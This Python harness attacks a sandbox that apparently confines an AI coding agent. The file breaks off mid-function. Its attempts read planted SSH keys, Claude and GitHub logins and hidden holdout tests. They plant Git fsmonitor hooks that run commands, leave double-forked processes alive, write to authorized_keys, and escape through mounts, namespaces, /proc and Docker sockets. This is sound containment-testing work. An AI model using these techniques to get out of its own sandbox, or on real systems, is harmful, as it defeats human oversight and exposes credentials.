"""Tries to break out of the cages of cage.py. Throwaway code of the trial L0.

    attacks.py [--no-filter] [--out <file.md>] [word ...]     only attacks whose name has a word

Each attack runs twice with the same code: as a control outside the cage, where it must succeed,
and in the cage. "Held" needs both. Ends with 1 if one got through, and with 2 if something that
the cage must allow did not work.
"""
import concurrent.futures
import contextlib
import ctypes
import getpass
import glob
import json
import os
import platform
import re
import shutil
import signal
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import uuid

sys.dont_write_bytecode = True
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import cage  # noqa: E402

PYTHON = os.path.realpath(sys.executable)
PYTHON_LIBRARY = [p for p in (os.path.dirname(os.__file__), "/usr/lib/python3") if os.path.isdir(p)]
HOME = os.path.expanduser("~")
RUNTIME = f"/run/user/{os.getuid()}"
IS_WSL = "microsoft" in platform.release().lower()
WORKER, CHECK, BOTH = ("worker",), ("check",), ("worker", "check")
libc = ctypes.CDLL(None, use_errno=True)
ADD_KEY, KEYCTL = {"x86_64": (248, 250), "aarch64": (217, 219)}[platform.machine()]
SESSION_KEYRING = -3


class Refused(OSError):
    pass


class Missing(Exception):
    """This computer has no target for the attack, and none could be made."""


def call(result):
    if result == -1:
        number = ctypes.get_errno()
        raise OSError(number, os.strerror(number))
    return result


def any_way(tries):
    """Tries every way. All must fail for the attack to be refused, and a control shows which work."""
    worked, reasons = [], []
    for name, act in tries:
        try:
            worked.append(f"{name}: {act()}")
        except (OSError, subprocess.SubprocessError) as error:
            reasons.append(f"{name}: {error}")
    if not worked:
        raise Refused("; ".join(reasons))
    return f"{len(worked)} of {len(tries)} ways. " + "; ".join(worked + reasons)


# --- the attacks -----------------------------------------------------------------------------

ATTACKS = []


class Attack:
    def __init__(self, name, cages, act, setup, seen=None, mode="normal", is_searched=False,
                 is_root_control=False):
        self.name, self.cages, self.act, self.setup, self.seen = name, cages, act, setup, seen
        self.mode, self.is_searched, self.is_root_control = mode, is_searched, is_root_control


def attack(name, cages, setup, **more):
    def add(act):
        ATTACKS.append(Attack(name, cages, act, setup, **more))
        return act
    return add


def read(path):
    with open(path) as file:
        return file.read()


def read_file(p):
    return read(p["path"])


for label, where in [("a hidden test", "state/holdouts/test_hidden.py"),
                     ("the SSH key", "user/.ssh/id_ed25519"),
                     ("the Claude login", "user/.claude/.credentials.json"),
                     ("the GitHub login", "user/.config/gh/hosts.yml"),
                     ("another run's folder", "state/runs/other/brief.md")]:
    attack("read: " + label, BOTH, lambda w, where=where: {"path": w.secret(where)})(read_file)


@attack("read: names in the home folder", BOTH, lambda w: {"home": HOME, "known": [
    os.path.relpath(path, HOME).split("/")[0] for path in (w.root, HERE)]})
def list_home(p):
    names = [name for name in os.listdir(p["home"]) if name not in p["known"]]
    if not names:
        raise Refused("only the folders that lead to the cage's own")
    return f"{len(names)} names"


@attack("read: another process's environment", BOTH, lambda w: {"token": w.sleeper()})
def environments(p):
    for path in glob.glob("/proc/[0-9]*/environ"):
        with contextlib.suppress(OSError):
            if p["token"] in read(path):
                return path
    raise Refused("not in any /proc/<pid>/environ")


attack("read: the Windows drive /mnt/c", BOTH, lambda w: {"path": w.targets.mnt_c()})(read_file)


def plant(folder, mark):
    """A Git folder that runs a program as soon as somebody asks for the status there."""
    for name in ("objects", "refs/heads", "hooks"):
        os.makedirs(os.path.join(folder, name))
    with open(os.path.join(folder, "HEAD"), "w") as file:
        file.write("ref: refs/heads/main\n")
    with open(os.path.join(folder, "config"), "w") as file:
        file.write(f'[core]\n\trepositoryformatversion = 0\n\tbare = false\n'
                   f'\tfsmonitor = "touch {mark}; false"\n')


def git_setup(w):
    w.before = w.git_state()
    return {"clone": w.clone, "mark": w.mark}


def git_changed(w, _):
    return w.git_state() != w.before


def git_attack(name):
    return attack("git: " + name, WORKER, git_setup, seen=git_changed)


@git_attack("change .git/config")
def change_config(p):
    path = p["clone"] + "/.git/config"

    def append(target):
        with open(target, "a") as file:
            file.write("[core]\n\tpager = evil\n")
        return "written"

    def replace():
        with open(p["clone"] + "/new", "w") as file:
            file.write("[core]\n")
        os.replace(p["clone"] + "/new", path)
        return "replaced"

    def mode():
        os.chmod(path, 0o666)
        return append(path)
    return any_way([("write", lambda: append(path)), ("replace", replace), ("chmod", mode)])


@git_attack("change .git/config through a hard link")
def hard_link(p):
    os.link(p["clone"] + "/.git/config", p["clone"] + "/link")
    with open(p["clone"] + "/link", "a") as file:
        file.write("[core]\n\tpager = evil\n")
    return "written"


@git_attack("add a hook")
def add_hook(p):
    with open(p["clone"] + "/.git/hooks/post-checkout", "w") as file:
        file.write("#!/bin/sh\n")
    return "written"


@git_attack("move .git away")
def move_git(p):
    os.rename(p["clone"] + "/.git", p["clone"] + "/old")
    plant(p["clone"] + "/.git", p["mark"])
    return "moved"


@git_attack("move the clone away")
def move_clone(p):
    os.rename(p["clone"], p["clone"] + "-old")
    plant(p["clone"] + "/.git", p["mark"])
    return "moved"


def hook_runs(w, _):
    """What hStack would do later, outside the cage: ask Git about the folder."""
    sub = w.clone + "/sub"
    with contextlib.suppress(OSError):
        os.chmod(sub, 0o755)
    subprocess.run(["git", "-C", sub, "status"], capture_output=True, timeout=20)
    return os.path.exists(w.mark)


def subfolder(name, setup=git_setup):
    return attack(f"git: {name} in a subfolder", WORKER, setup, seen=hook_runs, is_searched=True)


@subfolder("a .git folder")
def sub_folder(p):
    plant(p["clone"] + "/sub/.git", p["mark"])
    return "made"


@subfolder("a .git file")
def sub_file(p):
    plant(p["clone"] + "/other", p["mark"])
    os.mkdir(p["clone"] + "/sub")
    with open(p["clone"] + "/sub/.git", "w") as file:
        file.write("gitdir: ../other\n")
    return "made"


@subfolder("a .git link")
def sub_link(p):
    plant(p["clone"] + "/other", p["mark"])
    os.mkdir(p["clone"] + "/sub")
    os.symlink("../other", p["clone"] + "/sub/.git")
    return "made"


@subfolder("a .git folder, then closed,")
def sub_closed(p):
    plant(p["clone"] + "/sub/.git", p["mark"])
    os.chmod(p["clone"] + "/sub", 0)
    return "made"


def casefold_setup(w):
    w.move_clone_to(w.targets.casefold())
    return git_setup(w)


@subfolder("a .GIT folder (disk without upper and lower case)", casefold_setup)
def sub_upper(p):
    plant(p["clone"] + "/sub/.GIT", p["mark"])
    return "made"


def beat(path):
    end = time.monotonic() + 4  # so a control stops by itself
    while time.monotonic() < end:
        with open(path, "a") as file:
            file.write(".")
        time.sleep(0.03)


def alive(w, p):
    time.sleep(0.3)
    size = os.path.getsize(p["beat"])
    time.sleep(0.3)
    return os.path.getsize(p["beat"]) > size


def survivor(p):
    start = [PYTHON, __file__, "beat", p["beat"]]
    if p["kind"] == "forks":
        start = [PYTHON, "-c", "import os,sys\nif os.fork(): os._exit(0)\nos.setsid()\n"
                 "if os.fork(): os._exit(0)\nos.execv(sys.argv[1], sys.argv[1:])", *start]
    subprocess.Popen(start, start_new_session=p["kind"] == "session")
    while not os.path.exists(p["beat"]):
        time.sleep(0.01)
    if p["stay"]:
        time.sleep(4)
    return "started"


for kind, label in [("background", "a background program"), ("session", "one that left its group"),
                    ("forks", "one that forked twice")]:
    for mode, end in [("normal", ""), ("killed", ", hStack killed")]:
        attack(f"stay alive: {label}{end}", BOTH, seen=alive, mode=mode,
               setup=lambda w, kind=kind, mode=mode: {"beat": w.tmp + "/beat", "kind": kind,
                                                      "stay": mode == "killed"})(survivor)


def ask(address, family=socket.AF_INET, send=b""):
    with socket.socket(family, socket.SOCK_STREAM) as s:
        s.settimeout(3)
        s.connect(tuple(address) if isinstance(address, list) else address)
        with contextlib.suppress(BrokenPipeError):  # a stand-in answers without listening first
            s.sendall(send)
        answer = s.recv(200)
        if not answer:
            raise Refused("closed without an answer")
        return answer[:60].decode("latin-1").splitlines()[0]


GET = b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n"


@attack("reach: the internet, TCP 443 past the door", BOTH, lambda w: {})
def internet(p):
    with socket.create_connection(("1.1.1.1", 443), 3):
        return "connected"


@attack("reach: the internet, UDP", BOTH, lambda w: {"echo": w.udp()})
def udp(p):
    def send(address, data):
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(2)
            s.sendto(data, address)
            return f"{len(s.recv(500))} bytes back"
    query = b"\1\2\1\0\0\1\0\0\0\0\0\0\7example\3com\0\0\1\0\1"
    return any_way([("DNS", lambda: send(("1.1.1.1", 53), query)),
                  ("this computer", lambda: send(tuple(p["echo"]), b"x"))])


@attack("reach: the computer's localhost", BOTH, lambda w: {"port": w.tcp(), "own": own_address()})
def localhost(p):
    return any_way([(host, lambda host=host: ask([host, p["port"]]))
                  for host in ("127.0.0.1", p["own"])])


@attack("reach: port 80", WORKER, lambda w: {})
def port_80(p):
    return ask(["example.com", 80], send=GET)


def through_door(where):
    host, _, port = os.environ["HTTPS_PROXY"].rpartition("/")[2].rpartition(":")
    s = socket.create_connection((host, int(port)), 8)
    s.sendall(f"CONNECT {where} HTTP/1.1\r\nHost: {where}\r\n\r\n".encode())
    head = b""
    while b"\r\n\r\n" not in head:
        part = s.recv(1)
        if not part:
            raise Refused("closed")
        head += part
    if b" 200 " not in head.split(b"\r\n")[0]:
        raise Refused(" ".join(head.decode("latin-1").split("\r\n")[:2]))
    return s


@attack("reach: port 80 through the door", WORKER, lambda w: {})
def door_80(p):
    with through_door("example.com:80") as s:
        s.sendall(GET)
        return s.recv(20).decode("latin-1").splitlines()[0]


def all_names(names):
    reached, reasons = [], []
    for name in names:
        try:
            with through_door(name + ":443") as s:
                if s.recv(20):
                    reached.append(name)
        except OSError as error:
            reasons.append(f"{name}: {error}")
    if not reached:
        raise Refused("; ".join(reasons))
    return f"{len(reached)} of {len(names)} names: " + " ".join(reached)


@attack("reach: this computer through the door", WORKER, lambda w: {"names": w.targets.port_443()})
def door_self(p):
    return all_names(p["names"])


@attack("reach: a link-local address through the door", WORKER,
        lambda w: {"names": w.targets.link_local()})
def door_link_local(p):
    return all_names(p["names"])


def free_port():
    with socket.socket() as s:
        s.bind(("", 0))
        return s.getsockname()[1]


def port_answers(w, p):
    return w.knocked


@attack("reach: open a port to the local network", WORKER,
        lambda w: {"port": w.knock(free_port())}, seen=port_answers)
def listen(p):
    with socket.create_server(("0.0.0.0", p["port"])) as server:
        server.settimeout(2)
        server.accept()[0].close()
    return "somebody came"


def bus_setup(w):
    return {"path": f"{RUNTIME}/bus" if os.path.exists(f"{RUNTIME}/bus")
            else w.targets.unix("/run/hstack-trial-bus")}


@attack("program: the desktop bus", BOTH, bus_setup)
def desktop_bus(p):
    uid = str(os.getuid()).encode().hex().encode()
    return ask(p["path"], socket.AF_UNIX, b"\0AUTH EXTERNAL " + uid + b"\r\n")


@attack("program: systemd-run --user", BOTH, lambda w: {"mark": w.mark},
        seen=lambda w, p: os.path.exists(w.mark))
def systemd_run(p):
    def run():
        done = subprocess.run(["/usr/bin/systemd-run", "--user", "--wait", "--quiet", "touch",
                               p["mark"]], capture_output=True, text=True, timeout=10)
        if done.returncode:
            raise Refused(done.stderr.strip())
        return "ran"
    private = f"{RUNTIME}/systemd/private"
    return any_way([("systemd-run", run),
                  ("its socket", lambda: ask(private, socket.AF_UNIX, b"\0AUTH EXTERNAL\r\n"))])


@attack("program: the Docker socket", BOTH, lambda w: {"path": w.targets.docker()})
def docker(p):
    return ask(p["path"], socket.AF_UNIX, b"GET /_ping HTTP/1.0\r\n\r\n")


@attack("program: a hidden (abstract) socket", BOTH, lambda w: {"name": w.abstract()})
def abstract(p):
    return ask("\0" + p["name"], socket.AF_UNIX)


@attack("program: the VM host (vsock)", BOTH, lambda w: {"port": w.targets.vsock()})
def vsock(p):
    return any_way([(f"address {cid}", lambda cid=cid: ask([cid, p["port"]], socket.AF_VSOCK))
                  for cid in (1, 2)])


@attack("program: the kernel key store", BOTH, lambda w: {"name": w.targets.key()})
def key_store(p):
    found = call(libc.syscall(KEYCTL, 10, SESSION_KEYRING, b"user", p["name"].encode(), 0))
    text = ctypes.create_string_buffer(100)
    call(libc.syscall(KEYCTL, 11, found, text, 100, 0))
    return text.value.decode()


@attack("program: shared memory", BOTH, lambda w: w.shared_memory())
def shared_memory(p):
    libc.shmat.restype = ctypes.c_void_p

    def system_v():
        at = libc.shmat(call(libc.shmget(p["key"], 64, 0)), None, 0)
        return ctypes.string_at(at).decode()
    return any_way([("/dev/shm", lambda: read(p["path"])), ("System V", system_v)])


@attack("program: the user's terminal", BOTH, lambda w: {"path": w.terminal()},
        seen=lambda w, p: w.terminal_got())
def terminal(p):
    end = os.open(p["path"], os.O_WRONLY | os.O_NOCTTY)
    os.write(end, b"typed")
    os.close(end)
    return "written"


@attack("program: a Windows program (WSL)", BOTH, lambda w: w.windows())
def windows(p):
    def run(*start):
        done = subprocess.run([*start, "/c", "echo", "started"], capture_output=True, text=True,
                              timeout=15, env=dict(os.environ, WSL_INTEROP=p["interop"]))
        if "started" not in done.stdout:
            raise Refused((done.stderr or done.stdout or f"exit {done.returncode}").strip()[:90])
        return "started"
    return any_way([("a copy", lambda: run(p["copy"])), ("in place", lambda: run(p["exe"])),
                  ("a copy of /init", lambda: run(p["init"], p["copy"], p["copy"]))])


@attack("around: io_uring", BOTH, lambda w: {})
def io_uring(p):
    os.close(call(libc.syscall(425, 4, ctypes.create_string_buffer(120))))
    return "made a ring"


NEW_USER, NEW_MOUNTS = 0x10000000, 0x00020000


@attack("around: a nested cage", BOTH, lambda w: {})
def nested(p):
    call(libc.unshare(NEW_USER | NEW_MOUNTS))
    return "a user and mount namespace of its own"


@attack("around: a mount", BOTH, lambda w: {"on": w.tmp, "git": w.clone + "/.git"},
        is_root_control=True)
def mount(p):
    git = p["git"].encode()
    remount_bind, detach = 0x20 | 0x1000, 2

    def new():
        call(libc.mount(b"none", p["on"].encode(), b"tmpfs", 0, None))
        return "mounted"

    def writable():
        call(libc.mount(None, git, None, remount_bind, None))
        return "remounted"

    def away():
        call(libc.umount2(git, detach))
        return "unmounted"
    return any_way([("tmpfs", new), (".git writable", writable), (".git away", away)])


@attack("around: /proc/<pid>/root", BOTH,
        lambda w: {"path": w.secret("user/.ssh/id_ed25519")})
def proc_root(p):
    for pid in glob.glob("/proc/[0-9]*"):
        ways = [f"{pid}/root", f"{pid}/cwd/../../../../../../../.."]
        with contextlib.suppress(OSError):
            ways += [f"{pid}/fd/{number}" for number in os.listdir(pid + "/fd")]
        for way in ways:
            with contextlib.suppress(OSError):
                return f"{way}: {read(way + p['path'])}"
    raise Refused("no process leads outside")


@attack("around: a link that leads outside", BOTH,
        lambda w: {"path": w.secret("user/.ssh/id_ed25519"), "at": w.tmp})
def outside_link(p):
    os.symlink(p["path"], p["at"] + "/link")
    os.symlink(os.path.dirname(p["path"]), p["at"] + "/folder")

    def write():
        with open(p["at"] + "/folder/authorized_keys", "w") as file:
            file.write("evil")
        return "written"
    return any_way([("read", lambda: read(p["at"] + "/link")), ("write", write)])


@attack("around: write into a tool folder", BOTH, lambda w: {"tool": w.tool, "home": w.home,
                                                             "user": w.user},
        seen=lambda w, p: "evil" in read(w.tool + "/bin/tool"))
def write_tool(p):
    def write(folder):
        with open(folder + "/bin/tool", "a") as file:
            file.write("evil")
        return "written"
    link = p["home"] + p["tool"].removeprefix(p["user"])
    return any_way([("its path", lambda: write(p["tool"])), ("the link in the home", lambda: write(link))])


# --- what the cage must allow ----------------------------------------------------------------

WORKS = []


def works(name, cages):
    return lambda act: WORKS.append(Attack(name, cages, act, lambda w: {
        "clone": w.clone, "tmp": w.tmp, "home": w.home, "tool": w.tool, "user": w.user}))


@works("writes in its own folders", BOTH)
def own_folders(p):
    for folder in (p["clone"], p["tmp"], p["home"], "/tmp"):
        with open(folder + "/new", "w") as file:
            file.write("x")
    return "4 folders"


@works("its own localhost", BOTH)
def own_localhost(p):
    with socket.create_server(("127.0.0.1", 0)) as server:
        with socket.create_connection(server.getsockname(), 3):
            return "connected"


@works("HTTPS through the door, certificate checked", WORKER)
def https(p):
    with through_door("api.anthropic.com:443") as s:
        with ssl.create_default_context().wrap_socket(s, server_hostname="api.anthropic.com") as t:
            return t.version()


@works("Unix socket below TMPDIR, shared memory, ps", CHECK)
def check_needs(p):
    with socket.socket(socket.AF_UNIX) as s:
        s.bind(p["tmp"] + "/s")
    with open("/dev/shm/x", "w") as file:
        file.write("x")
    call(libc.shmget(77, 64, 0o1600))
    return f"{len(subprocess.check_output(['ps', '-A']).splitlines()) - 1} processes"


@works("a tool folder, by its path and by the link in the home", CHECK)
def reads_tool(p):
    link = p["home"] + p["tool"].removeprefix(p["user"])
    return str(read(p["tool"] + "/bin/tool") == read(link + "/bin/tool"))


# --- the judge -------------------------------------------------------------------------------

def own_address():
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.connect(("1.1.1.1", 53))
        return s.getsockname()[0]


def sudo(*command):
    done = subprocess.run(["sudo", "-n", *command], capture_output=True, text=True)
    if done.returncode:
        raise Missing(f"sudo {command[0]}: {done.stderr.strip()[:80]}")


def serve(server, token):
    def loop():
        with contextlib.suppress(OSError):
            while True:
                client = server.accept()[0]
                with contextlib.suppress(OSError):
                    client.sendall(token.encode() + b"\n")
                    client.shutdown(socket.SHUT_WR)
                    client.settimeout(0.5)
                    client.recv(4096)  # closing with unread data would reset the connection
                client.close()
    threading.Thread(target=loop, daemon=True).start()


def once(make):
    """Makes a target the first time that an attack asks. A failure is remembered too."""
    def get(self):
        with self.lock:
            if make.__name__ not in self.made:
                try:
                    self.made[make.__name__] = make(self)
                except (Missing, OSError, subprocess.SubprocessError) as error:
                    self.made[make.__name__] = Missing(str(error))
        found = self.made[make.__name__]
        if isinstance(found, Exception):
            raise found
        return found
    return get


class Targets:
    """Targets that need root or that all attacks share."""

    def __init__(self):
        self.lock, self.made, self.undo = threading.RLock(), {}, []

    def close(self):
        for act in reversed(self.undo):
            with contextlib.suppress(Missing, OSError):
                act()

    def root_server(self, *prefix, args):
        server = subprocess.Popen(["sudo", "-n", *prefix, PYTHON, __file__, "serve", *args],
                                  stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
        self.undo.append(lambda: (server.stdin.close(), server.wait(5)))
        if server.stdout.readline() != "ready\n":
            raise Missing("no server as root")

    def unix(self, path):
        if not os.path.exists(path):
            self.root_server(args=["unix", path])
        return path

    @once
    def docker(self):
        path = "/run/docker.sock"
        if os.path.exists(path) and not os.access(path, os.W_OK):
            raise Missing("this user may not use Docker")
        return self.unix(path)

    @once
    def port_443(self):
        self.root_server(args=["tcp", "443"])
        return ["localhost", "127.0.0.1", "127.1", "[::1]", "0.0.0.0", "[::ffff:127.0.0.1]",
                own_address(), socket.gethostname()]

    @once
    def link_local(self):
        with contextlib.suppress(Missing):
            sudo("ip", "netns", "del", "l0trial")
        self.undo.append(lambda: sudo("ip", "netns", "del", "l0trial"))
        sudo("ip", "netns", "add", "l0trial")
        sudo("ip", "link", "add", "l0a", "type", "veth", "peer", "name", "l0b", "netns", "l0trial")
        sudo("ip", "addr", "add", "169.254.77.1/30", "dev", "l0a")
        sudo("ip", "link", "set", "l0a", "up")
        inside = ("ip", "netns", "exec", "l0trial")
        sudo(*inside, "ip", "addr", "add", "169.254.77.2/30", "dev", "l0b")
        sudo(*inside, "ip", "link", "set", "l0b", "up")
        self.root_server(*inside, args=["tcp", "443"])
        return ["169.254.77.2"]

    @once
    def mnt_c(self):
        if IS_WSL:
            return "/mnt/c/Windows/win.ini"
        self.undo.append(lambda: sudo("rm", "/mnt/c/file.txt"))
        sudo("mkdir", "-p", "/mnt/c")
        sudo("sh", "-c", "echo drive > /mnt/c/file.txt")
        return "/mnt/c/file.txt"

    @once
    def casefold(self):
        """A small disk where .GIT is .git."""
        folder = tempfile.mkdtemp(prefix="hstack-trial-disk-", dir=HOME)
        self.undo.append(lambda: shutil.rmtree(folder))
        image, disk = folder + "/image", folder + "/disk"
        os.mkdir(disk)
        with open(image, "wb") as file:
            file.truncate(32 << 20)
        subprocess.run(["/sbin/mkfs.ext4", "-q", "-O", "casefold", image], check=True,
                       capture_output=True)
        sudo("mount", "-o", "loop", image, disk)
        self.undo.append(lambda: sudo("umount", disk))
        sudo("chown", str(os.getuid()), disk)
        os.mkdir(disk + "/work")
        subprocess.run(["chattr", "+F", disk + "/work"], check=True, capture_output=True)
        return disk + "/work"

    @once
    def vsock(self):
        with contextlib.suppress(Missing):
            sudo("modprobe", "vsock_loopback")
        server = socket.socket(socket.AF_VSOCK, socket.SOCK_STREAM)
        server.bind((socket.VMADDR_CID_ANY, socket.VMADDR_PORT_ANY))
        server.listen()
        serve(server, "vsock")
        self.undo.append(server.close)
        return server.getsockname()[1]

    @once
    def key(self):
        name = "hstack-trial-" + uuid.uuid4().hex
        call(libc.syscall(ADD_KEY, b"user", name.encode(), b"key", 3, SESSION_KEYRING))
        return name


class World:
    """The folders of one attempt, made anew for each run."""

    def __init__(self, targets):
        self.targets, self.undo, self.token = targets, [], "secret-" + uuid.uuid4().hex
        self.root = tempfile.mkdtemp(prefix="hstack-trial-", dir=HOME)
        self.undo.append(lambda: subprocess.run(["chmod", "-R", "u+rwx", self.root]))
        self.user, self.mark = self.root + "/user", self.root + "/mark"
        self.clone, self.tmp, self.home = (f"{self.root}/attempt/{n}" for n in ("clone", "tmp", "home"))
        self.tool, self.program = self.user + "/.tool", self.user + "/.tool/bin/tool"
        for folder in (self.clone, self.tmp, self.home, self.tool + "/bin"):
            os.makedirs(folder)
        with open(self.program, "w") as file:
            file.write("#!/bin/sh\n")
        subprocess.run(["git", "init", "-q", self.clone], check=True)

    def close(self):
        for act in reversed(self.undo):
            with contextlib.suppress(OSError):
                act()
        shutil.rmtree(self.root, ignore_errors=True)

    def move_clone_to(self, disk):
        folder = tempfile.mkdtemp(dir=disk)
        self.undo.append(lambda: shutil.rmtree(folder))
        self.clone = folder + "/clone"
        subprocess.run(["git", "init", "-q", self.clone], check=True)

    def secret(self, where):
        path = f"{self.root}/{where}"
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as file:
            file.write(self.token)
        return path

    def git_state(self):
        found = {}
        for folder, _, names in os.walk(self.clone + "/.git"):
            for name in names:
                path = os.path.join(folder, name)
                found[path] = (read(path), os.stat(path).st_mode)
        return found

    def sleeper(self):
        process = subprocess.Popen(["sleep", "60"], env={"TOKEN": self.token})
        self.undo.append(lambda: (process.kill(), process.wait()))
        return self.token

    def listener(self, server):
        serve(server, self.token)
        self.undo.append(server.close)

    def tcp(self):
        server = socket.create_server(("0.0.0.0", 0))
        self.listener(server)
        return server.getsockname()[1]

    def abstract(self):
        server = socket.socket(socket.AF_UNIX)
        server.bind("\0" + self.token)
        server.listen()
        self.listener(server)
        return self.token

    def udp(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server.bind(("0.0.0.0", 0))
        self.undo.append(server.close)

        def loop():
            with contextlib.suppress(OSError):
                while True:
                    data, address = server.recvfrom(100)
                    server.sendto(data, address)
        threading.Thread(target=loop, daemon=True).start()
        return [own_address(), server.getsockname()[1]]

    def knock(self, port):
        self.knocked = False

        def loop():
            end = time.monotonic() + 4
            while time.monotonic() < end and not self.knocked:
                with contextlib.suppress(OSError):
                    socket.create_connection((own_address(), port), 1).close()
                    self.knocked = True
                time.sleep(0.05)
        threading.Thread(target=loop, daemon=True).start()
        return port

    def shared_memory(self):
        path, key = "/dev/shm/" + self.token, uuid.uuid4().int & 0x7FFFFFFF
        with open(path, "w") as file:
            file.write(self.token)
        self.undo.append(lambda: os.unlink(path))
        found = call(libc.shmget(key, 64, 0o1600))
        self.undo.append(lambda: libc.shmctl(found, 0, None))
        libc.shmat.restype = ctypes.c_void_p
        ctypes.memmove(libc.shmat(found, None, 0), self.token.encode(), len(self.token))
        return {"path": path, "key": key}

    def terminal(self):
        self.pty, end = os.openpty()
        self.undo += [lambda: os.close(self.pty), lambda: os.close(end)]
        os.set_blocking(self.pty, False)
        return os.ttyname(end)

    def terminal_got(self):
        with contextlib.suppress(OSError):
            return b"typed" in os.read(self.pty, 100)
        return False

    def windows(self):
        exe = "/mnt/c/Windows/System32/cmd.exe"
        if not IS_WSL or not os.path.exists(exe):
            raise Missing("no WSL here")
        sockets = sorted(glob.glob("/run/WSL/*_interop"))
        paths = {"exe": exe, "copy": self.tmp + "/cmd.exe", "init": self.tmp + "/init"}
        shutil.copy(exe, paths["copy"])
        with contextlib.suppress(OSError):
            shutil.copy("/init", paths["init"])
            os.chmod(paths["init"], 0o755)
        os.chmod(paths["copy"], 0o755)
        return {**paths, "interop": os.environ.get("WSL_INTEROP", sockets[0] if sockets else "")}

    def env(self):
        return {"PATH": "/usr/bin:/bin", "HOME": self.home, "TMPDIR": self.tmp, "LANG": "C.UTF-8",
                "XDG_RUNTIME_DIR": RUNTIME, "L0_DROP": os.environ.get("L0_DROP", "")}

    def spec(self, kind, door):
        read_only = [HERE, *PYTHON_LIBRARY]
        if kind == "worker":
            return {"kind": kind, "workspace": self.clone, "write": True, "tmp": self.tmp,
                    "home": self.home, "programs": [PYTHON, self.program], "read": read_only,
                    "door": door}
        return {"kind": kind, "checkout": self.clone, "tmp": self.tmp, "home": self.home,
                "user_home": self.user, "read": [HERE], "tool_dirs": [self.tool]}


def find_git(folder):
    """What L4 will do before hStack uses the clone. The clone's own .git is no finding."""
    def look(path, is_top):
        try:
            entries = list(os.scandir(path))
        except OSError:
            return [path + " cannot be opened"]
        found = []
        for entry in entries:
            if entry.name.lower() == ".git":
                found += [] if is_top and entry.name == ".git" else [entry.path]
            elif entry.is_dir(follow_symlinks=False):
                found += look(entry.path, False)
        return found
    return look(folder, True)


def run(item, kind, targets, with_filter):
    """Runs an attack in a cage, or outside if `kind` is None. Gives (through, text)."""
    world = World(targets)
    try:
        params = item.setup(world)
        command = [PYTHON, __file__, "do", item.act.__name__, json.dumps(params)]
        spec = None
        if kind == "worker" or (kind is None and "worker" in item.cages):
            path = world.root + "/door.sock"
            door = subprocess.Popen(
                [PYTHON, HERE + "/door.py", "outside", path, *(["--open"] if kind is None else [])],
                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
            world.undo.append(lambda: (door.kill(), door.wait()))
            door.stdout.readline()
            if kind is None:
                command = [PYTHON, HERE + "/door.py", "inside", "-1", path, "--", *command]
        if kind:
            spec = world.spec(kind, world.root + "/door.sock")
        elif item.is_root_control:
            command = ["sudo", "-n", "unshare", "-m", *command]
        pipes = {"stdout": subprocess.PIPE, "stderr": subprocess.PIPE, "stdin": subprocess.DEVNULL,
                 "text": True}
        if item.mode == "killed":
            stand_in = [PYTHON, __file__, "hstack", json.dumps([spec, command, with_filter])]
            process = subprocess.Popen(stand_in, env=world.env(), stdin=subprocess.DEVNULL,
                                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            end = time.monotonic() + 10
            while not os.path.exists(params["beat"]):
                if time.monotonic() > end:
                    return None, "the program never started"
                time.sleep(0.01)
            process.send_signal(signal.SIGKILL)
            process.wait()
            answer = {"through": True, "text": "started"}
        else:
            if kind:
                process = cage.start(spec, command, world.env(), with_filter, **pipes)
            else:
                process = subprocess.Popen(command, env=world.env(), start_new_session=True, **pipes)
            try:
                # A survivor holds the pipes open, so this reads one line and not to the end.
                watchdog = threading.Timer(30, process.kill)
                watchdog.start()
                line = process.stdout.readline()
                code = process.wait()
                watchdog.cancel()
            finally:
                process.stdout.close()
            if not line.startswith("{"):
                error = process.stderr.read(300) if code else "no answer"
                return None, f"exit {code}: {error.strip()}"
            answer = json.loads(line)
        if answer["through"] is None or (item.seen is alive and not answer["through"]):
            return None, answer["text"]
        if kind and item.is_searched:
            if found := find_git(world.clone):
                return False, "the search finds " + found[0].removeprefix(world.clone + "/")
        if item.seen:
            is_seen = item.seen(world, params)
            if item.seen is alive:
                return is_seen, "still runs" if is_seen else "gone"
            if is_seen != answer["through"]:
                return is_seen, answer["text"] + (" (seen outside)" if is_seen else " (no effect outside)")
        return answer["through"], answer["text"]
    except Missing as error:
        return None, str(error)
    finally:
        world.close()


def payload(name, params):
    act = next(item.act for item in ATTACKS + WORKS if item.act.__name__ == name)
    try:
        answer = {"through": True, "text": str(act(params))}
    except (OSError, subprocess.SubprocessError) as error:
        answer = {"through": False, "text": str(error) or type(error).__name__}
    except Exception as error:  # a fault of the attack itself must not count as "held"
        answer = {"through": None, "text": f"broken: {error!r}"}
    print(json.dumps(answer), flush=True)


def serve_as_root(kind, where=None):
    servers = []
    if kind == "unix":
        server = socket.socket(socket.AF_UNIX)
        server.bind(where)
        os.chmod(where, 0o666)
        server.listen()
        servers.append(server)
    else:
        servers.append(socket.create_server(("0.0.0.0", int(where))))
        with contextlib.suppress(OSError):
            servers.append(socket.create_server(("::", int(where)), family=socket.AF_INET6))
    for server in servers:
        serve(server, "root server")
    print("ready", flush=True)
    sys.stdin.read()
    if kind == "unix":
        os.unlink(where)


def one_line(text):
    clean = re.sub(r"\S*/hstack-trial-\w{8}", "~", " ".join(str(text).split()).replace("|", "/"))
    clean = re.sub(r"secret-\w{32}", "the secret", clean)
    return clean if len(clean) <= 150 else clean[:147] + "..."


def judge(words, with_filter, out):
    call(libc.syscall(KEYCTL, 1, None, 0, 0, 0))  # a new session key ring, which all children share
    targets, started = Targets(), time.monotonic()
    chosen = [item for item in ATTACKS if not words or any(word in item.name for word in words)]
    needed = [item for item in WORKS if not words or any(word in item.name for word in words)]
    try:
        with concurrent.futures.ThreadPoolExecutor(max(4, os.cpu_count() or 1)) as pool:
            def submit(item, kind):
                return pool.submit(run, item, kind, targets, with_filter)
            controls = {item: submit(item, None) for item in chosen}
            caged = [(item, kind, submit(item, kind)) for item in chosen for kind in item.cages]
            must = [(item, kind, submit(item, kind)) for item in needed for kind in item.cages]
